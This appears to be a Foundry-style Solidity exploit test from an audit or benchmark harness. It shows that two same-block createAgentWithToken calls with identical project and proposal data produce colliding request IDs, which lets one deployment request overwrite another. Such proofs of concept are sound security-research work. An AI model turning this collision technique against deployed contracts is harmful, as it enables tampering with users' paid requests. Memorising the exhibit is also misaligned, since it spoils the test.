// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L15_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    string internal constant PROPOSAL = "eyJ0eXBlIjoiREEifQ==";
    string internal constant URL1 = "https://server1.example";
    string internal constant URL2 = "https://server2.example";

    function _setup() private {
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);

        mockToken.mint(USER, 1000);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // First request
        vm.prank(USER);
        bytes32 requestID1 = blueprint.createAgentWithToken(
            projectId, PROPOSAL, address(0), URL1, address(mockToken)
        );

        // Second request with same projectId & proposal, different serverURL, same block
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            projectId, PROPOSAL, address(0), URL2, address(mockToken)
        );
        vm.prank(USER);
        (bool ok2, bytes memory ret2) = address(blueprint).call(data);
        assertTrue(ok2, "second colliding request reverted; overwrite impossible");

        bytes32 requestID2 = abi.decode(ret2, (bytes32));
        assertEq(requestID1, requestID2, "requestIDs did not collide");

        // Worker picks up the request, then deployment owner updates config on the first requestID
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID1);

        vm.prank(USER);
        blueprint.updateWorkerDeploymentConfig(
            address(mockToken), projectId, requestID1, "updated-config"
        );

        // The surviving request must still be distinguishable
        assertEq(blueprint.getLatestDeploymentRequestID(USER), requestID1, "latest request overwritten");
    }
}
